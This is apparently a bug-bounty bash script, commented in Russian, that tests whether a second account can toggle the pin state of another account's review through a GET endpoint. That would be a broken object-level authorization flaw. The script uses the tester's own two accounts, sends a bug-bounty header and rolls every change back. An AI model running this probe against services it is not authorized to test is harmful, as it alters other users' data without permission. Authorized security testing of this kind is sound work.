#!/usr/bin/env bash
# step13_pin_switch.sh — Шаг 13: BOLA-write на review/pin-switch (GET с побочным эффектом).
#
# Почему: в бандле найден переключатель pin() => GET review/pin-switch?id=<int>,
# гейт на клиенте — только право review.edit С КОНТЕКСТОМ ФИРМЫ.
# В шагах 2-3 проверялись create-answer/create-tag/delete-*, а ветки *-switch
# и set-status — ни разу.
#
# Почему pin, а не hidden/spam: pin меняет только порядок (не видимость),
# обратим одним повтором, не делает отзыв публичным.
#
# Порядок: baseline -> контроль (свой) -> откат -> атака (чужой) -> проверка -> откат.
# Откат в trap: при обрыве канала состояние будет возвращено.
#
# Usage: bash _tools/step13_pin_switch.sh   -> _session/_tmp/step13_pin.txt
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh
H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
OUT="_session/_tmp/step13_pin.txt"; : > "$OUT"
log(){ echo "$@" | tee -a "$OUT"; }

T1="$MR_ACC1_JWT"; T2="$MR_ACC2_JWT"
RID=13386107          # отзыв ACC1 на своей фирме 96978
FIRM=96978

state_dump(){ # state_dump <label>
  curl -s -m 30 -H "Authorization: Bearer $T1" -H "$H_BB" \
    "$API/review/index?ReviewSearch%5Bfirm_id%5D=$FIRM&per-page=50" -o /tmp/ps.json
  ST_LABEL="$1" ST_RID="$RID" python3 - <<'PY' | tee -a "$OUT"
import json, os
lab = os.environ['ST_LABEL']; rid = int(os.environ['ST_RID'])
try:
    d = json.load(open('/tmp/ps.json'))
except Exception as e:
    print(f"    [{lab}] parse_error {e}"); raise SystemExit
items = d if isinstance(d, list) else (d.get('data') or [])
m = [x for x in items if x.get('id') == rid]
if not m:
    print(f"    [{lab}] отзыв {rid} НЕ найден"); raise SystemExit
it = m[0]
print(f"    [{lab}] pinned={it.get('pinned')} hidden={it.get('hidden')} is_spam={it.get('is_spam')} status={it.get('status')}")
PY
}

sw(){ # sw <token> <label> <path+query>
  printf -- '  %-46s ' "$2"
  curl -s -m 40 -g -H "Authorization: Bearer $1" -H "$H_BB" \
    "$API/$3" -o /tmp/sw.json -w 'http=%{http_code} '
  printf '%s\n' "$(head -c 220 /tmp/sw.json)" | tee -a "$OUT"
  sleep 1.5
}

cleanup(){
  log ""
  log "### CLEANUP $(date -Is)"
  curl -s -m 30 -H "Authorization: Bearer $T1" -H "$H_BB" \
    "$API/review/index?ReviewSearch%5Bfirm_id%5D=$FIRM&per-page=50" -o /tmp/ps.json
  P=$(ST_RID="$RID" python3 - <<'PY' 2>/dev/null
import json, os
rid = int(os.environ['ST_RID'])
d = json.load(open('/tmp/ps.json')); items = d if isinstance(d, list) else (d.get('data') or [])
m = [x for x in items if x.get('id') == rid]
print(m[0].get('pinned') if m else 'missing')
PY
)
  log "pinned сейчас = $P"
  if [ "$P" = "True" ]; then
    log "откат: снимаю закрепление (свой отзыв, ACC1)"
    curl -s -m 30 -g -H "Authorization: Bearer $T1" -H "$H_BB" \
      "$API/review/pin-switch?id=$RID" -o /tmp/sw.json -w 'http=%{http_code}\n' | tee -a "$OUT"
    sleep 1.5
  fi
  state_dump "after-cleanup"
  log "=== END $(date -Is) ==="
}
trap cleanup EXIT

log "=== STEP13 PIN-SWITCH BOLA $(date -Is) ==="
log "review=$RID  firm=$FIRM (владелец ACC1)  атакующий=ACC2"
log ""
log "### 1. BASELINE"
state_dump "baseline"
log ""
log "### 2. КОНТРОЛЬ (ACC1 -> свой): эндпоинт живой?"
sw "$T1" "pin-switch (свой, ACC1)" "review/pin-switch?id=$RID"
state_dump "после контроля"
log ""
log "### 3. ОТКАТ контроля"
sw "$T1" "pin-switch (свой, ACC1)" "review/pin-switch?id=$RID"
state_dump "после отката"
log ""
log "### 4. АТАКА (ACC2 -> отзыв ACC1)"
sw "$T2" "pin-switch (ЧУЖОЙ, ACC2)" "review/pin-switch?id=$RID"
state_dump "после атаки"
log ""
log "### 5. ОТКАТ атаки"
sw "$T1" "pin-switch (свой, ACC1)" "review/pin-switch?id=$RID"
state_dump "после отката атаки"
log ""
log "ИНТЕРПРЕТАЦИЯ:"
log "  атака 200 + pinned изменился -> BOLA-write ПОДТВЕРЖДЁН"
log "  атака 403/404               -> ownership проверяется"
log "  атака 200, pinned тот же    -> 200 без эффекта, НЕ находка"
